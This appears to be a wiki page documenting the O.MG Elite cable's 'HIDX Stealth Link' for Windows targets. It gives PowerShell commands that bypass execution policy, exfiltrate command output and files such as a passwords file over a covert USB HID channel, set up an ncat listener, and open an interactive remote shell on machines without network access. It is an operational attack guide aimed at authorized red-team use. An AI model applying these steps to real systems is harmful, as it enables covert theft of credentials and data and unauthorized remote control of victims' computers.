# HIDX Stealth Link: Windows

## Table of Contents
- [Windows Tooling](#windows-tooling)
- [Prerequisites](#prerequisites)
- [HIDX Stealth Link: Covert Exfiltration](#hidx-stealth-link:--covert-exfiltration)
  * [Downloading](#downloading)
    + [Identifying the endpoint](#identifying-the-endpoint)
  * [Using](#using)
  * [Advanced Methods of Data Exfiltration](#advanced-methods-of-data-exfiltration)
- [HIDX Stealth Link: Covert Proxy](#hidx-stealth-link:--covert-proxy)
    + [Identifying the endpoint](#identifying-the-endpoint-1)
    + [Remote Shell in Action](#remote-shell-in-action)
    + [Advanced](#advanced)
      - [Debug and Verbose Mode](#debug-and-verbose-mode)
- [Issues / Known Challenges](#issues---known-challenges)
    + [HIDXExfil: The term 'HIDXExfil is not recognized ...](#hidxexfil--the-term--hidxexfil-is-not-recognized-)
    + [HIDXShell: The term 'HIDXShell is not recognized ...](#hidxshell--the-term--hidxshell-is-not-recognized-)
    + [Fatal error, tries exhausted must stop](#fatal-error--tries-exhausted-must-stop)
    + [Error: No O.MG Device found. Check VID/PID](#error--no-omg-device-found-check-vid-pid)
    + [Messages missing content or malformed](#messages-missing-content-or-malformed)
    + [Slow Shell or Data Transfer](#slow-shell-or-data-transfer)

## Windows Tooling
There are currently two ways to utilize HIDX Stealth Link on Windows Targets "Covert Exfiltration" and "Covert Proxy", these allow you to either collect data and store the output on, or through the O.MG Elite device or you can send commands using it. These implementations are configurable on the O.MG Device and those settings are covered in their own Wiki Page. 

For Windows tooling, we provide two Proof of Concepts (PoC) that provide a general reference implementation that can be customized or modified to suit your deployments. You can join #omg-general-chat, if you have any questions. These implementations work for both HIDX Steal Link: Covert Exfiltration and HIDX Stealth Link: Covert Proxy. 

## Prerequisites

The only major requirement for the Windows side is PowerShell 5.X. Depending on the targets configuration and way of execution, you may need to allow the execution of scripts. This can be done in multiple ways:

 - The easiest way is to start powershell with the parameter `-executionpolicy bypass`

 ```powershell
powershell.exe -ep bypass 
```
- Or Globally:
```powershell
Set-Execution-Policy -ExecutionPolicy Unrestricted
```
Both POCs are provided as a PowerShell function compatible with PowerShell 5 or greater. Because they are provided as a function you can either copy it into your payload and run the function in the same script, or you can save the code as a PowerShell Script (ps1) and launch it later repeatedly with very few commands to trigger it. This is up to you for each deployment both options are supported. 

## HIDX Stealth Link: Covert Exfiltration ###
Covert Exfiltration on Windows is a specialized version of the script to allow copying of data using PowerShells native functionality. Currently it supports redirecting output to the endpoint (pipe) and static message output using the `-Message` argument. Pairing these together can allow you to build PowerShell payloads that utilize the exfiltration capabilities without the need of interaction or a network connection. 

### Downloading

After deploying the O.MG Elite device on the  Windows target, Covert Exfiltration is as easy as importing the Proof of Concept `import-module .\win-hidexfil.ps1`, which can be downloaded here: [`win-hidexfil.ps1`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidexfil.ps1)

The latest version will always be in the beta branch repo on the O.MG Firmware repository. 

#### Identifying the endpoint ####

After importing the Powershell PoC, the script can be used simply by executing the function `HIDXExfil` with either a `-Message` definded or an output redirected.
When plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification. 

The device can be defined via the `VendorID` and `ProductID` parameters: `HIDXExfil -VendorID D3C0 -ProductID D34D`. _Note: When not defined, the PoC uses the default values of the OMG device (D3C0&D3C0)._ 

### Using

After importing the PoC, `import-module .\win-hidexfil.ps1`, data can then be exfiltrated by executing the function and defining the desired output. A few examples are listed below, for further instructions, refer to the PoCs description.

- Getting the output of a command:
```powershell
whoami | HIDXExfil
```
Will result in piping the output of the command `whoami` into the function which will then send it over the HIDX Stealth Link to exfiltrate its content
- Getting the output of a file:
```powershell
cat C:\passwords.txt | HIDXExfil
```
Will result in the content being sent to the HIDXExfil function and sent or looted to the O.MG Device.  All contents will be copied as-is, however error-prone formats (archives etc) may be unstable (see Known Issues), plain text formats are ideal.

- Sending a message:
```powershell
HIDXExfil -VendorID D3C0 -ProductID D34D -Message "Hello World"
```
Exfiltrating the string "Hello World", while defining a specific O.MG device.

### Advanced Methods of Data Exfiltration
Primarily most users will use `HIDX File` capabilities of their O.MG Elite device, however you can also utilize the HIDX TCP Connection to stream data as well. 

After the correct [`configuration of HIDX settings and the setup of the listener`](https://github.com/O-MG/O.MG-Firmware/wiki/Elite-Early-Access#configure-hidx-for-proxy), you can then perform exfiltration commands using the `HIDXExfil` function.

To collect content this way is possible using any TCP Server tool like `ncat` or similar:
```bash
ncat -kvl 0.0.0.0 9999`
```
Which would create a listening TCP server for you to get content. When content is written to the HIDX Stealth link, it will come out as client messages on the TCP Server. 


## HIDX Stealth Link: Covert Proxy ###
A bidirectional, interactive PowerShell-like connection can be achieved using the [`win-hidshell.ps1 PoC`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/powershell/win-hidshell.ps1) in combination with our [`Universal Python listener`](https://github.com/O-MG/O.MG-Firmware/blob/beta/tools/HIDX/python/universal-hidxcli.py).

After the correct [`configuration of HIDX settings and the setup of the listener`](https://github.com/O-MG/O.MG-Firmware/wiki/Elite-Early-Access#configure-hidx-for-proxy), the Proof of Concept needs to be imported via Powershell: `import-module .\win-hidshell.ps1`

#### Identifying the endpoint ####

After importing the Powershell PoC, the script can be used simply by executing the function `HIDXshell`.
When plugging in your OMG Device you must identify the HID Endpoint to use. Setting a specific VID/PID can help with this identification. 

The device can be defined via the `VendorID` and `ProductID` parameters: `HIDXshell -VendorID D3C0 -ProductID D34D`. When not defined, the PoC uses the default values of the OMG device (D3C0&D3C0).

The system should now be ready to receive commands. If you get any error messages, look to the Known Issues section to see if they are related. 

![HIDXshell powershell](https://imgur.com/bdykYWh.png)

#### Remote Shell in Action 

If everything went successful, and the listener has a connection to the O.MG device, Powershell commands and syntax can now be used to interact with the system remotely.

![Py execution](https://imgur.com/G6EN61d.png)

_Keep in mind: A network connection is only established between your host and the OMG device, slow connections may be expected. The target system does not need any network connection at all._

#### Advanced 

##### Debug and Verbose Mode

The function supports `-Verbose` and `-Debug`. In Verbose mode the function will report all output and transactions that take place in both HEX and ASCII. This is useful to troubleshoot and verify content. 

![Verbose Mode](https://i.imgur.com/mb2iUSx.png)

## Issues / Known Challenges
This is a list of known issues you may experience while using this PoC software and how to work around them.

#### HIDXExfil: The term 'HIDXExfil is not recognized ... 
In the current PowerShell instance the function has not been imported. This may happen for a number of reasons. However generally using `Import-Module` again or copying the function back in will solve this issue. If it persists check your shell path and execution policy to ensure unsigned functions can be loaded. 

#### HIDXShell: The term 'HIDXShell is not recognized ... 
In the current PowerShell instance the function has not been imported. This may happen for a number of reasons. However generally using `Import-Module` again or copying the function back in will solve this issue. If it persists check your shell path and execution policy to ensure unsigned functions can be loaded. 

#### Fatal error, tries exhausted must stop
If you get this error, the auto-reconnect code has given up. This means that the software has lost communication to the cable greater then the allowed tries. This means the O.MG Device may have turned off HIDX Stealth Link or was removed after a successful connection. 
The `-Tries` argument in `HIDXExfil` or `HIDXShell` can be used to increase this retry amount

#### Error: No O.MG Device found. Check VID/PID
Prior to connecting no O.MG Device was found. If this happens it means either the O.MG Device does not support HIDX Stealth Link (Non-Elite) or HIDX Stealth Link was not enabled. Ensure your configuration and try again with the POC code.  

#### Messages missing content or malformed
In order to balance speed and reliability messages have limited error checking before being sent over the HIDX Stealth Link. This can result in message chunks being lost. If you see a message or a command (such as `dir`) where output is malformed you can resend the data again or continue, the original data is not harmed.

#### Slow Shell or Data Transfer
HIDX travels through the cable as a means of connecting to systems which would not normally have a network connection or when needs require extra stealth. Because of this transfer is slower,  it will take more time to transfer files or read data from the shell. This is to be expected.

In certain situations you can set the "Experimental Speed Multiplier" under USB Settings on the O.MG Elite device to increase speed on supported devices. 

